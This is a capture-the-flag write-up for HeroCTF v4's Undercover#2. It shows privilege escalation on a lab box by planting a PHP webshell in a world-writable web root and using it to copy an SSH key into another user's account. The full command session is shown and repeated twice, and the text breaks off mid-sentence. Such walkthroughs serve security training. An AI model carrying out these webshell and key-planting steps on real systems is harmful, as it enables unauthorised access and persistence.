# Undercover#2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E7D1F731748D5AFE`
> Repository: HeroCTF/HeroCTF_v4
> Original path: System/undercover2/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v4/blob/33057ed37e9c119c4ac9f949c9c14c451e46af4c/System/undercover2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** HeroCTF V 4
**Difficulty:** 

## Description

Now that you proved yourself, You have to assess the security of one of their developpers systems. He's a very good coder, but not that good at keeping his system safe. Could you report to us any vulnerabilities you find in his system? The base credentials are: NB: the content of the website is not relevant, you should get a 500 anyway ;) Format : <REDACTED_FLAG> Author : Log_s

## Concept

Now that you proved yourself, You have to assess the security of one of their developpers systems. He's a very good coder, but not that good at keeping his system safe. Could you report to us any vulnerabilities you find in his system? The base credentials are: NB: the content of the website is not relevant, you should get a 500 anyway ;) Format : <REDACTED_FLAG> Author : Log_s

## Objective

Reproduce the documented solution for Undercover#2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write up
- Write up (command 2)

## Tools

curl

## Phases

### analysis: Write up

We can connect as user. It turns out, that the folder /var/www/html is world writable. We also notice that the apache server is running as the dev user, instead of the www-data user. The easy thing to do here, is to write a webshell into the /var/www/html folder. You can echo it, or use vim. And here we go. Let's get a shell. To do so, we can simply copy our public ssh key to a world readable place, like the /tmp folder. Using our webshell, we can just copy the key to dev's .ssh folder. At this

Documented artifact:
user@e3eb9614f8a6:~$ ps -aux
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root           1  0.0  0.0  18388  3064 ?        Ss   10:47   0:00 /bin/bash /root/start.sh
root          12  0.0  0.0 327136 16904 ?        Ss   10:47   0:00 /usr/sbin/apache2 -k start
root          14  0.0  0.0  72312  5756 ?        S    10:47   0:00 /usr/sbin/sshd -D
dev           15  0.0  0.0 331780 12912 ?        S    10:47   0:00 /usr/sbin/apache2 -k start
dev           16  0.0  0.0 331772 12368 ?        S    10:47   0:00 /usr/sbin/apache2 -k start
dev           17  0.0  0.0 331536  8916 ?        S    10:47   0:00 /usr/sbin/apache2 -k start
dev           18  0.0  0.0 331536  8916 ?        S    10:47   0:00 /usr/sbin/apache2 -k start
dev           19  0.0  0.0 331536  8916 ?        S    10:47   0:00 /usr/sbin/apache2 -k start
root          22  0.0  0.0 103864  7168 ?        Ss   10:47   0:00 sshd: user [priv]
user          33  0.0  0.0 103864  3680 ?

**Expected:** user@e3eb9614f8a6:~$ ls -ld /var/www/html
drwxrwxrwx 1 root root 4096 Apr  8 10:48 /var/www/html
...
user@e3eb9614f8a6:~$ curl localhost/shell.php?cmd=id
uid=1000(dev) gid=1000(dev) groups=1000(dev)
...
user@e3eb9614f8a6:~$ cp ~/.ssh/id_rsa.pub /tmp/authorized_keys
...
user@e3eb9614f8a6:~$ curl localhost/shell.php?cmd=mkdir%20/home/dev/.ssh
user@e3eb9614f8a6:~$ curl localhost/shell.php?cmd=cp%20/tmp/authorized_keys%20/home/dev/.ssh
user@e3eb9614f8a6:~$ ssh dev@localhost
Welcome to Ubuntu 18.04.6 LTS (GNU/Linux 5.13.0-39-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage
This system has been minimized by removing packages and content that are
not required on a system that users do not log into.

To restore this content, you can run the 'unminimize' command.

The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

dev@e3eb9614f8a6:~$ id
uid=1000(dev) gid=1000(dev) groups=

### analysis: Write up (command 2)

We can connect as user. It turns out, that the folder /var/www/html is world writable. We also notice that the apache server is running as the dev user, instead of the www-data user. The easy thing to do here, is to write a webshell into the /var/www/html folder. You can echo it, or use vim. And here we go. Let's get a shell. To do so, we can simply copy our public ssh key to a world readable place, like the /tmp folder. Using our webshell, we can just copy the key to dev's .ssh folder. At this

**Expected:** user@e3eb9614f8a6:~$ ls -ld /var/www/html
drwxrwxrwx 1 root root 4096 Apr  8 10:48 /var/www/html
...
user@e3eb9614f8a6:~$ curl localhost/shell.php?cmd=id
uid=1000(dev) gid=1000(dev) groups=1000(dev)
...
user@e3eb9614f8a6:~$ cp ~/.ssh/id_rsa.pub /tmp/authorized_keys
...
user@e3eb9614f8a6:~$ curl localhost/shell.php?cmd=mkdir%20/home/dev/.ssh
user@e3eb9614f8a6:~$ curl localhost/shell.php?cmd=cp%20/tmp/authorized_keys%20/home/dev/.ssh
user@e3eb9614f8a6:~$ ssh dev@localhost
Welcome to Ubuntu 18.04.6 LTS (GNU/Linux 5.13.0-39-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage
This system has been minimized by removing packages and content that are
not required on a system that users do not log into.

To restore this content, you can run the 'unminimize' command.

The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

dev@e3eb9614f8a6:~$ id
uid=1000(dev) gid=1000(dev) groups=

## Source

- Repository: `HeroCTF/HeroCTF_v4`
- Path: `System/undercover2/README.md`
- Commit: `33057ed37e9c119c4ac9f949c9c14c451e46af4c`
- URL: https://github.com/HeroCTF/HeroCTF_v4/blob/33057ed37e9c119c4ac9f949c9c14c451e46af4c/System/undercover2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
